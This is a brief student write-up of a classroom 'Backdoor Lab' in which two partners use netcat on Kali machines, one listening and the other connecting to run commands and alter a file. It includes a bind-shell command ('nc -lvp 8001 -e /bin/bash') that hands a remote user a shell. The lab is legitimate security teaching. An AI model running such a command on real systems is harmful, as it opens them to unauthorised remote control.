
***
Backdoor Lab
In today's assignment, we practiced remoting into another user's Kali machine and running commands from their machine to cause changes to their system. 

***
### Helpful Steps / Info
## Config (Bob)
* `nc -lvp 8001` to allow Eve to connect 
* Eve Performs commands that result in text displayed on Bobs system
* `nc -lvp 8001 -e /bin/bash` allows Eve to connect and run commands
* Eve changes a file on bobs computer
## Config (Eve)
* Connects to bobs computer on port 8001
* Outputs text on bobs computer
* Connects again and runs commands `hostname`
* Runs `ifconfig` command to get network info
* Modifys `FaceEvidenceHere.txt` file

## Progress:
Overall the lab went very smoothly I had no real issues configuring or running any commands. Elizabeth was my partner and the lab was a success. 